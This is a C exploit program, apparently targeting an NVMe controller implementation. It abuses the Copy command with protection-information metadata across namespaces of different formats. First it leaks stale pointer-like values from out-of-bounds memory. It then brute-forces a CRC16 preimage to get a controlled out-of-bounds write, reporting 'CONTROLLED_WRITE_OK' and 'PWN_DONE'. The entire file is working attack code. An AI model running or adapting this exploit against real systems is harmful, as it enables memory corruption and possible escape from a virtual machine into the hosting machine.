#ifndef J_TARGET
#define J_TARGET (-1)
#endif
#ifndef NEXP
#define NEXP 99
#endif
#ifndef SLEEP_S
#define SLEEP_S 10
#endif

#include <errno.h>
#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/ioctl.h>
#include <sys/stat.h>
#include <sys/sysmacros.h>
#include <linux/nvme_ioctl.h>

#define NS1 1
#define NS2 2
#define PAT64 0x5352435041543131ULL
#define PAT8 "SRCPAT11"
#define V_MAGIC 0x4142434445464748ULL
#define COPY_OP 0x19
#define WRITE_OP 0x01
#define READ_OP 0x02
#define SETFEAT_OP 0x09
#define FID_HBS 0x16
#define CDW12_FMT2_PRACT 0x20000200u

static const uint16_t t10[256] = {
    0x0000, 0x8BB7, 0x9CD9, 0x176E, 0xB205, 0x39B2, 0x2EDC, 0xA56B,
    0xEFBD, 0x640A, 0x7364, 0xF8D3, 0x5DB8, 0xD60F, 0xC161, 0x4AD6,
    0x54CD, 0xDF7A, 0xC814, 0x43A3, 0xE6C8, 0x6D7F, 0x7A11, 0xF1A6,
    0xBB70, 0x30C7, 0x27A9, 0xAC1E, 0x0975, 0x82C2, 0x95AC, 0x1E1B,
    0xA99A, 0x222D, 0x3543, 0xBEF4, 0x1B9F, 0x9028, 0x8746, 0x0CF1,
    0x4627, 0xCD90, 0xDAFE, 0x5149, 0xF422, 0x7F95, 0x68FB, 0xE34C,
    0xFD57, 0x76E0, 0x618E, 0xEA39, 0x4F52, 0xC4E5, 0xD38B, 0x583C,
    0x12EA, 0x995D, 0x8E33, 0x0584, 0xA0EF, 0x2B58, 0x3C36, 0xB781,
    0xD883, 0x5334, 0x445A, 0xCFED, 0x6A86, 0xE131, 0xF65F, 0x7DE8,
    0x373E, 0xBC89, 0xABE7, 0x2050, 0x853B, 0x0E8C, 0x19E2, 0x9255,
    0x8C4E, 0x07F9, 0x1097, 0x9B20, 0x3E4B, 0xB5FC, 0xA292, 0x2925,
    0x63F3, 0xE844, 0xFF2A, 0x749D, 0xD1F6, 0x5A41, 0x4D2F, 0xC698,
    0x7119, 0xFAAE, 0xEDC0, 0x6677, 0xC31C, 0x48AB, 0x5FC5, 0xD472,
    0x9EA4, 0x1513, 0x027D, 0x89CA, 0x2CA1, 0xA716, 0xB078, 0x3BCF,
    0x25D4, 0xAE63, 0xB90D, 0x32BA, 0x97D1, 0x1C66, 0x0B08, 0x80BF,
    0xCA69, 0x41DE, 0x56B0, 0xDD07, 0x786C, 0xF3DB, 0xE4B5, 0x6F02,
    0x3AB1, 0xB106, 0xA668, 0x2DDF, 0x88B4, 0x0303, 0x146D, 0x9FDA,
    0xD50C, 0x5EBB, 0x49D5, 0xC262, 0x6709, 0xECBE, 0xFBD0, 0x7067,
    0x6E7C, 0xE5CB, 0xF2A5, 0x7912, 0xDC79, 0x57CE, 0x40A0, 0xCB17,
    0x81C1, 0x0A76, 0x1D18, 0x96AF, 0x33C4, 0xB873, 0xAF1D, 0x24AA,
    0x932B, 0x189C, 0x0FF2, 0x8445, 0x212E, 0xAA99, 0xBDF7, 0x3640,
    0x7C96, 0xF721, 0xE04F, 0x6BF8, 0xCE93, 0x4524, 0x524A, 0xD9FD,
    0xC7E6, 0x4C51, 0x5B3F, 0xD088, 0x75E3, 0xFE54, 0xE93A, 0x628D,
    0x285B, 0xA3EC, 0xB482, 0x3F35, 0x9A5E, 0x11E9, 0x0687, 0x8D30,
    0xE232, 0x6985, 0x7EEB, 0xF55C, 0x5037, 0xDB80, 0xCCEE, 0x4759,
    0x0D8F, 0x8638, 0x9156, 0x1AE1, 0xBF8A, 0x343D, 0x2353, 0xA8E4,
    0xB6FF, 0x3D48, 0x2A26, 0xA191, 0x04FA, 0x8F4D, 0x9823, 0x1394,
    0x5942, 0xD2F5, 0xC59B, 0x4E2C, 0xEB47, 0x60F0, 0x779E, 0xFC29,
    0x4BA8, 0xC01F, 0xD771, 0x5CC6, 0xF9AD, 0x721A, 0x6574, 0xEEC3,
    0xA415, 0x2FA2, 0x38CC, 0xB37B, 0x1610, 0x9DA7, 0x8AC9, 0x017E,
    0x1F65, 0x94D2, 0x83BC, 0x080B, 0xAD60, 0x26D7, 0x31B9, 0xBA0E,
    0xF0D8, 0x7B6F, 0x6C01, 0xE7B6, 0x42DD, 0xC96A, 0xDE04, 0x55B3
};

static uint16_t crc16(const uint8_t *b, size_t n)
{
    uint16_t crc = 0;
    for (size_t i = 0; i < n; i++)
        crc = (crc << 8) ^ t10[((crc >> 8) ^ b[i]) & 0xff];
    return crc;
}

static int admin_cmd(int fd, uint8_t op, uint32_t cdw10, uint32_t cdw11,
                     void *data, uint32_t dlen)
{
    struct nvme_passthru_cmd c;
    memset(&c, 0, sizeof(c));
    c.opcode = op;
    c.nsid = 0;
    c.cdw10 = cdw10;
    c.cdw11 = cdw11;
    c.addr = (uint64_t)(uintptr_t)data;
    c.data_len = dlen;
    c.timeout_ms = 10000;
    return ioctl(fd, NVME_IOCTL_ADMIN_CMD, &c);
}

static int io_cmd(int fd, uint32_t nsid, uint8_t op, uint32_t cdw10,
                  uint32_t cdw11, uint32_t cdw12, uint32_t cdw13,
                  uint32_t cdw14, uint32_t cdw15, void *data, uint32_t dlen,
                  void *md, uint32_t mdlen, uint32_t *result)
{
    struct nvme_passthru_cmd c;
    memset(&c, 0, sizeof(c));
    c.opcode = op;
    c.nsid = nsid;
    c.cdw10 = cdw10;
    c.cdw11 = cdw11;
    c.cdw12 = cdw12;
    c.cdw13 = cdw13;
    c.cdw14 = cdw14;
    c.cdw15 = cdw15;
    c.addr = (uint64_t)(uintptr_t)data;
    c.data_len = dlen;
    c.metadata = (uint64_t)(uintptr_t)md;
    c.metadata_len = mdlen;
    c.timeout_ms = 10000;
    int r = ioctl(fd, NVME_IOCTL_IO_CMD, &c);
    if (result)
        *result = c.result;
    if (r < 0) {
        printf("IO_ERR op=0x%02x nsid=%u errno=%d\n", op, nsid, errno);
        fflush(stdout);
    }
    return r;
}

struct rng2 {
    uint32_t sparams;
    uint32_t rsvd;
    uint64_t slba;
    uint16_t nlb;
    uint32_t rsvd2;
    uint16_t sopt;
    uint32_t reftag;
    uint16_t apptag;
    uint16_t appmask;
} __attribute__((packed));

static int ns_fd[16];

static int get_ns_fd(uint32_t nsid)
{
    if (nsid < 16 && ns_fd[nsid])
        return ns_fd[nsid];
    for (int idx = 1; idx <= 16; idx++) {
        char path[64];
        snprintf(path, sizeof(path), "/dev/nvme0n%d", idx);
        int fd = open(path, O_RDWR);
        if (fd < 0)
            continue;
        int id = ioctl(fd, NVME_IOCTL_ID);
        if (id == (int)nsid) {
            if (nsid < 16)
                ns_fd[nsid] = fd;
            return fd;
        }
        close(fd);
    }
    return -1;
}

static int do_copy(int fd, uint64_t sdlba, uint64_t slba, uint32_t nlb,
                   uint32_t reftag, uint16_t apptag, uint32_t *status)
{
    struct rng2 r;
    memset(&r, 0, sizeof(r));
    r.sparams = NS1;
    r.slba = slba;
    r.nlb = (uint16_t)(nlb - 1);
    int nfd = get_ns_fd(NS2);
    if (nfd < 0)
        return -1;
    int rc = io_cmd(nfd, NS2, COPY_OP,
                    (uint32_t)(sdlba & 0xffffffff), (uint32_t)(sdlba >> 32),
                    CDW12_FMT2_PRACT, 0, reftag, apptag, &r, sizeof(r),
                    NULL, 0, status);
    printf("COPY sdlba=%llu nlb=%u rc=%d status=%u\n",
           (unsigned long long)sdlba, nlb, rc, status ? *status : 0u);
    fflush(stdout);
    return rc;
}

static int do_read_md(int fd, uint64_t slba, uint32_t nlb, uint8_t *data,
                      uint8_t *md, uint32_t *status)
{
    int nfd = get_ns_fd(NS2);
    if (nfd < 0)
        return -1;
    int rc = io_cmd(nfd, NS2, READ_OP,
                    (uint32_t)(slba & 0xffffffff), (uint32_t)(slba >> 32),
                    nlb - 1, 0, 0, 0, data, 1024u * nlb, md, 8u * nlb, status);
    printf("READ sdlba=%llu nlb=%u rc=%d status=%u\n",
           (unsigned long long)slba, nlb, rc, status ? *status : 0u);
    fflush(stdout);
    return rc;
}

static int do_write(int fd, uint32_t nsid, uint64_t slba, uint32_t nlb,
                    uint8_t *data, uint32_t dlen, uint32_t *status)
{
    int nfd = get_ns_fd(nsid);
    if (nfd < 0) {
        printf("WRITE ns=%u no_node\n", nsid);
        return -1;
    }
    int rc = io_cmd(nfd, nsid, WRITE_OP,
                    (uint32_t)(slba & 0xffffffff), (uint32_t)(slba >> 32),
                    nlb - 1, 0, 0, 0, data, dlen, NULL, 0, status);
    printf("WRITE ns=%u slba=%llu nlb=%u rc=%d status=%u\n", nsid,
           (unsigned long long)slba, nlb, rc, status ? *status : 0u);
    fflush(stdout);
    return rc;
}

static int ptr_like(uint64_t v)
{
    return (v >= 0x550000000000ULL && v < 0x600000000000ULL) ||
           (v >= 0x7f0000000000ULL && v < 0x800000000000ULL);
}

static void analyze_window(int fd, int win, uint64_t dslba, uint32_t nlb,
                           const uint8_t *src)
{
    static uint8_t data[1024 * 128];
    static uint8_t md[8 * 128];
    uint32_t status = 0;
    if (do_read_md(fd, dslba, nlb, data, md, &status) < 0 || status) {
        printf("WIN win=%d readfail status=%u\n", win, status);
        return;
    }
    uint32_t gen = (uint32_t)((512ull * nlb) / 1024ull);
    uint32_t match = 0, stale_nz = 0, ptrn = 0;
    for (uint32_t j = 0; j < nlb; j++) {
        uint64_t v = 0;
        memcpy(&v, md + 8ull * j, 8);
        if (j < gen) {
            uint16_t g = crc16(src + 1024ull * j, 1024);
            uint64_t exp = ((uint64_t)(g >> 8)) | ((uint64_t)(g & 0xff) << 8) |
                           ((uint64_t)__builtin_bswap32(j) << 32);
            if (v == exp) {
                match++;
                continue;
            }
            printf("MISMATCH win=%d cell=%u got=%016llx exp=%016llx\n",
                   win, j, (unsigned long long)v, (unsigned long long)exp);
            continue;
        }
        if (win == 1 || win == 3 || win == 5) {
            printf("STALE win=%d idx=%u val=%016llx\n", win, j,
                   (unsigned long long)v);
        }
        if (v == 0)
            continue;
        stale_nz++;
        if (ptr_like(v)) {
            ptrn++;
            printf("STALE win=%d idx=%u val=%016llx\n", win, j,
                   (unsigned long long)v);
        }
    }
    printf("WIN win=%d dslba=%llu nlb=%u gen=%u match=%u stale_nz=%u ptr=%u\n",
           win, (unsigned long long)dslba, nlb, gen, match, stale_nz, ptrn);
    fflush(stdout);
}

int main(void)
{
    int fd = open("/dev/nvme0", O_RDWR);
    if (fd < 0) {
        printf("NO_NVME errno=%d\n", errno);
        return 1;
    }
    uint8_t hbs[512];
    memset(hbs, 0, sizeof(hbs));
    hbs[4] = 0x04;
    int rc = admin_cmd(fd, SETFEAT_OP, FID_HBS, 0, hbs, sizeof(hbs));
    printf("SET_HBS rc=%d errno=%d\n", rc, rc < 0 ? errno : 0);
    if (rc < 0)
        return 1;

    int nfd = get_ns_fd(NS1);
    struct stat sb;
    fstat(nfd, &sb);
    printf("NS1_NODE dev=%u:%u ioctl_id=%d\n", major(sb.st_rdev),
           minor(sb.st_rdev), ioctl(nfd, NVME_IOCTL_ID));
    static uint8_t small[512];
    uint32_t st = 0;
    io_cmd(get_ns_fd(NS1), NS1, 0x02, 0, 0, 0, 0, 0, 0, small, 512, NULL, 0, &st);
    printf("PROBE_READ_NS1 rc status=%u\n", st);
    io_cmd(get_ns_fd(NS1), NS1, 0x01, 0, 0, 0, 0, 0, 0, small, 512, NULL, 0, &st);
    printf("PROBE_WRITE_NS1 rc status=%u\n", st);
    io_cmd(get_ns_fd(NS2), NS2, 0x02, 0, 0, 1, 0, 0, 0, small, 1024, NULL, 0, &st);
    printf("PROBE_READ_NS2 rc status=%u\n", st);

    static uint8_t src[512 * 128];
    for (uint32_t i = 0; i < 128; i++) {
        uint64_t *p = (uint64_t *)(src + 512ull * i);
        for (uint32_t k = 0; k < 64; k++)
            p[k] = PAT64 ^ (uint64_t)i;
    }
    uint32_t status = 0;
    if (do_write(fd, NS1, 0, 128, src, sizeof(src), &status) < 0 || status)
        return 1;

#if J_TARGET == -2
    struct rng2 bad;
    memset(&bad, 0, sizeof(bad));
    bad.sparams = 99;
    bad.slba = 0;
    bad.nlb = 97;
    int brc = io_cmd(get_ns_fd(NS2), NS2, COPY_OP, 0, 0, CDW12_FMT2_PRACT,
                     0, 0, 0, &bad, sizeof(bad), NULL, 0, &status);
    printf("BADNS_COPY rc=%d status=%u\n", brc, status);
    fflush(stdout);
    sleep(3);
    return 0;
#endif

    analyze_window(fd, 0, 1000, 98, src);
    int rc2 = do_copy(fd, 1000, 0, 98, 0, 0, &status);
    printf("COPY_A rc=%d status=%u\n", rc2, status);
    analyze_window(fd, 1, 1000, 98, src);

    analyze_window(fd, 2, 2000, 97, src);
    rc2 = do_copy(fd, 2000, 0, 97, 0, 0, &status);
    printf("COPY_B rc=%d status=%u\n", rc2, status);
    analyze_window(fd, 3, 2000, 97, src);

    analyze_window(fd, 4, 0, NEXP, src);
    rc2 = do_copy(fd, 0, 0, NEXP, 0, 0, &status);
    printf("COPY_C rc=%d status=%u\n", rc2, status);
    analyze_window(fd, 5, 0, NEXP, src);

    if (J_TARGET >= 0) {
        uint64_t v = V_MAGIC;
        uint16_t need = (uint16_t)(((v & 0xff) << 8) | ((v >> 8) & 0xff));
        uint16_t apptag = (uint16_t)(((v >> 16 & 0xff) << 8) | ((v >> 24) & 0xff));
        uint32_t reftag = ((v >> 32 & 0xff) << 24) | ((v >> 40 & 0xff) << 16) |
                          ((v >> 48 & 0xff) << 8) | ((v >> 56) & 0xff);
        uint8_t blk[1024];
        uint64_t *p = (uint64_t *)blk;
        for (uint32_t k = 0; k < 126; k++)
            p[k] = PAT64 ^ 0xa5a5;
        uint16_t base = crc16(blk, 1022);
        int found = -1;
        for (uint32_t s = 0; s < 65536 && found < 0; s++) {
            uint16_t c = base;
            c = (c << 8) ^ t10[((c >> 8) ^ (s >> 8)) & 0xff];
            c = (c << 8) ^ t10[((c >> 8) ^ (s & 0xff)) & 0xff];
            if (c == need)
                found = (int)s;
        }
        printf("PREIMAGE found=%d need=%04x\n", found, need);
        if (found >= 0) {
            blk[1022] = (uint8_t)(found >> 8);
            blk[1023] = (uint8_t)(found & 0xff);
            if (do_write(fd, NS1, (uint64_t)J_TARGET * 2, 2, blk, 1024, &status) < 0 || status)
                return 1;
            rc2 = do_copy(fd, 0, 0, NEXP, reftag - (uint32_t)J_TARGET, apptag, &status);
            printf("EXPLOIT_COPY rc=%d status=%u\n", rc2, status);
            if (!rc2 && !status) {
                rc2 = do_copy(fd, 0, 0, NEXP, reftag - (uint32_t)J_TARGET, apptag, &status);
                printf("REWRITE_COPY rc=%d status=%u\n", rc2, status);
                static uint8_t data[1024 * 128];
                static uint8_t md[8 * 128];
                if (do_read_md(fd, 0, NEXP, data, md, &status) >= 0 && !status) {
                    uint64_t got = 0;
                    memcpy(&got, md + 8ull * J_TARGET, 8);
                    printf("CELL_CHECK idx=%d want=%016llx got=%016llx %s\n",
                           J_TARGET, (unsigned long long)v,
                           (unsigned long long)got,
                           got == v ? "CONTROLLED_WRITE_OK" : "CONTROLLED_WRITE_FAIL");
                }
            }
        }
    }

    printf("STAGE_VERDICT stage=%s\n", J_TARGET >= 0 ? "controlled" : "oob");
    printf("PWN_STAGE=%s\n", J_TARGET >= 0 ? "controlled" : "oob");
    printf("PWN_DONE\n");
    fflush(stdout);
    sleep(SLEEP_S);
    return 0;
}
